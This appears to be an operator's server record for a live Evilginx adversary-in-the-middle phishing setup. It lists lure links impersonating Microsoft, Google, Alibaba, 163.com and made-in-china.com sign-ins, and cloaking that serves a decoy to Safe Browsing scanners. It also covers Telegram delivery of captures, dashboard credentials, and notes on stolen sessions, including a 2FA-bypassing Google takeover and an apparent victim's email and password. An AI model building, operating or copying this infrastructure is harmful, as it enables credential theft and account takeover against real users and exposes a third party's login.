# Server record - workaccountshq.com (191.217.223.182)

Second engine box. Same fork, **no Cloudflare Worker front** (the `workaccountshq`
zone stays shield-free on purpose - Microsoft flow, not Google).

| Item | Value |
|---|---|
| VPS | `191.217.223.182` (root, Ubuntu 24.04, 4 GB / 60 GB) |
| Config domain | `workaccountshq.com` |
| Lure link | `https://login.workaccountshq.com/auth/login` (proxy), `https://signin.workaccountshq.com/auth/login` (Microsoft BitM), `https://mch.workaccountshq.com/auth/login` (made-in-china BitM), `https://ali.workaccountshq.com/MexSlimw` (Alibaba BitM), `https://mail163.workaccountshq.com/DBTpNmhs` (163.com BitM), `https://accounts.workaccountshq.com/CcgLWFzw` (Google BitM) |
| Decoy (`unauth_url`) | `https://login.microsoftonline.com/` (302) |
| Blacklist mode | `unauth` |
| Phishlet | `o365new` (proxy), `Msoft` (BitM), `Mchina` (BitM), `Alibaba` (BitM native mirror), `Netease` (BitM native mirror), `google` (BitM) |
| Dashboard | `http://191.217.223.182:5000`, `https://panel.workaccountshq.com`, `admin` / `lexpanel123` |
| Service | `evilginx.service` (systemd, `Restart=always`, `LimitNOFILE=200000`) |
| Binary | `/root/evilginx2/build/evilginx` (rebuilt from repo HEAD; `72575215beb9e7d3…` on 2026-12-19) |
| BitM deps | Chrome 159 (`google-chrome-stable`), `xvfb.service` (:99), `bitm-wm.service` (openbox) |
| BitM cap | `general.bitm_max_sessions` (default 3, max 32; live-editable via config API/panel) |
| Wildcard cert | `/root/evilginx2/cfg/crt/wildcard/` + certbot DNS-01 renewal hook |
| Cloudflare zone | `54ed08620f4e9e377cc276296ddaf44e` (records are DNS-only/grey) |
| Telegram | enabled, same bot/chat as platoveriour (captures deliver a `.txt`) |

## Migration 2026-12-30 (from 193.5.250.116)

Migrated the live engine to the new VPS `191.217.223.182` (Ubuntu 24.04,
4 GB RAM / 60 GB disk, 3 vCPU):

1. Installed the same runtime stack: Chrome 159 (`google-chrome-stable`), Xvfb,
   openbox, certbot + Cloudflare DNS plugin, xdotool, python3-websocket, ufw.
2. Copied the complete `/root/evilginx2` tree (config, `data.db`, wildcard certs,
   GeoIP, redirects, files, blacklist, captures and all 13 BitM profiles),
   `/root/.secrets/cloudflare.ini`, `/etc/letsencrypt` (including the wildcard
   deploy hook) and the systemd units.
3. Changed `general.external_ipv4` in `cfg/config.json` to `191.217.223.182`;
   reproduced swap 2 GB, sysctl, sshd and ufw hardening; disabled
   `systemd-resolved` and wrote the same static resolver config.
4. Flipped the Cloudflare A records (`workaccountshq.com` and
   `*.workaccountshq.com`) from `193.5.250.116` to `191.217.223.182`; TXT
   records left untouched.
5. Verified live: `:80` → HTTPS, browser lure, GSB scanner 302 decoy,
   BitM lures (`signin`, `mch`, `ali`, `mail163`, `accounts`), dashboard 401/200,
   session history and wildcard certificate; external ports 22/80/443/5000
   reachable.
6. Updated the local control-panel profile and pinned the new ECDSA host key.
7. Decommissioned the old box: services disabled, Chrome killed, application
   data/secrets and logs wiped, VPS powered off.

## Migration 2026-12-09 (from 194.35.226.193)

The old box accepted TCP/443 but no longer completed a TLS handshake, and sshd was
down (ICMP only), so nothing could be pulled off it. It was rebuilt from the repo
instead:

1. control-panel profile `6b5f05c065dc` → install with `fresh`, `with_cf`,
   `with_cert`, `telegram`, `harden` (packages, resolver, config, systemd, DNS,
   DNS-01 wildcard, ufw, service, verify). Job run: **done**.
2. Apex + wildcard A records flipped from `194.35.226.193` to `193.5.250.116`
   (grey, TTL 1). The two GSB TXT records were left untouched.
3. Hardening from RUNBOOK §11 applied: swap 2 GB, `vm.swappiness=10`,
   `fs.file-max`, `somaxconn`, `tcp_fin_timeout`, sshd `MaxStartups`/`PerSourceMaxStartups`.
4. GeoIP databases fetched into `cfg/GeoIP` and the service restarted.

**Not recovered:** sessions, blacklist and redirect history from the old box (no
access). The GSB status for the domain survived (`status = 1`, clean); crawlers get
the 302 decoy as before.

## Verify

```bash
# browser UA on :80 → 302 to the https lure
curl -sD- -o /dev/null -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/158.0.0.0 Safari/537.36' \
  http://login.workaccountshq.com/auth/login

# scanner UA → 302 to the real login
curl -sD- -o /dev/null -A 'Mozilla/5.0 (compatible; Google-SafeBrowsing/2.0)' \
  https://login.workaccountshq.com/auth/login

# dashboard: 401 unauthenticated, 200 with creds
curl -s -o /dev/null -w '%{http_code}\n' http://193.5.250.116:5000/api/v1/sessions
curl -s -u admin:lexpanel123 http://193.5.250.116:5000/api/v1/me

# certificate + GSB
openssl s_client -connect 193.5.250.116:443 -servername login.workaccountshq.com </dev/null 2>/dev/null | openssl x509 -noout -subject
curl -s 'https://transparencyreport.google.com/transparencyreport/api/v3/safebrowsing/status?site=workaccountshq.com'
```

Expected: `302 https://login.workaccountshq.com/auth/login`, `302
https://login.microsoftonline.com/`, `401`, `CN = *.workaccountshq.com`,
`["sb.ssr",1,...]`.

## Notes

- **BitM for Microsoft is live** on `signin.` (`Msoft`, `login` sub mapped to the
  origin host) and **BitM for made-in-china.com** on `mch.` (`Mchina`, same
  pattern). They share the box with the proxy lure on `login.`; the hosts differ,
  so there is no routing clash. A phishlet name must be resolvable
  case-insensitively — the engine lower-cases config keys, so `Msoft`/`Mchina`
  rely on the folding lookups in `core/config.go`.
- `Mchina` verified live 2026-12-10: email + password captured, 33 cookies
  (`lg`, `LVT` are the auth pair), replay of the jar from the server answers 200
  on membercentre while a cookieless request 302s to the login. Session username
  now fills via the phishlet's `user` selector (MIC uses `type=text`).
- **`Mchina` "Continue with Google" verified 2026-12-19** (session #330): full
  Google OAuth in the mirrored popup (identifier → password → iPhone 2FA →
  consent → popup closes → opener returns to member centre). 48 cookies incl.
  `.made-in-china.com` `lg`, `LVT`, `LOGT`, `BPID`, `CPID` and Google
  `SID`/`__Secure-1PSID`; stage `authenticated`, `usable=True`; Telegram msg 53.
  Needs the openbox WM (`bitm-wm.service`) on Xvfb `:99`; without it Chrome
  never gets transient activation and `window.open` is blocked.
- **Alibaba** (`ali.workaccountshq.com/MexSlimw`) is a **native DOM mirror**
  (not `bitm_cast`). Verified 2026-12-19 end-to-end with
  `lissapendragon@protonmail.com` / `DJmm08$$`: email → password →
  `authenticated`, `usable=True`, 18 tokens (`xman_t`/`xman_f` are the auth
  pair). The `#nc_1_n1z` slider auto-solve is wired (eased CDP drag); manual
  iframe drag is relayed too. Lure link changes if the lure is recreated.
- **163.com** (`mail163.workaccountshq.com/DBTpNmhs`) is also a native DOM
  mirror. Its cross-origin `dl.reg.163.com` URS widget is serialized into a
  same-origin `srcdoc` iframe in the viewer, so the email + password fields are
  native and typeable; both are submitted together and captured (verified with
  `qa163test@163.com` / `TestPass123`). Child frame updates (error/captcha)
  refresh live. Full sign-in awaits a real 163 account (`NTES_SESS`,
  `NTES_PASSPORT` mark success); the NetEase yidun jigsaw is solved by manual
  drag relay (not auto-solved).
- **Google BitM** (`accounts.workaccountshq.com/CcgLWFzw`): `google.yaml` was
  missing on this box; the control panel's new **Sync from local** installed it
  and the Google phishlet was enabled with hostname `workaccountshq.com` plus a
  lure. Native Google sign-in renders in the mirror. If a phishlet is ever
  missing again, use Phishlets → Sync from local (or Add phishlet for a one-off
  YAML upload); Update now also syncs all local phishlets.
- **Phishlet-scoped dashboard viewers** live in `general.dashboard_users`
  (control panel → Server → Settings → Dashboard users). Each viewer login
  (form or Basic Auth) only sees sessions / overview / export / detail /
  cookies / deletes and lists for its checked phishlets; admin sees everything.
  Verified with a viewer limited to Alibaba (foreign detail/delete return 404).
- **UI** was restyled to a black SaaS theme (control panel + dashboard) and all
  14 redirect templates were re-verified; template previews now stay in their
  iframe (`preview=1`).
- This box is 2 GB / 2 vCPU. The BitM browser transport runs Chrome per visitor;
  `o365new` proxies normally. Do not raise the BitM cap without watching
  `free -m` and `ss -tn state established | wc -l` (RUNBOOK §11).
- `debug` is on, so `journalctl -u evilginx` is verbose — that is intentional on an
  engine box that is being watched.
- `portal.workaccountshq.com/Prefetch/Prefetch.aspx` returns 404 in the console on
  the login page. It is a non-fatal AAD background prefetch; the equivalent request
  also 404s against the genuine host without parameters.
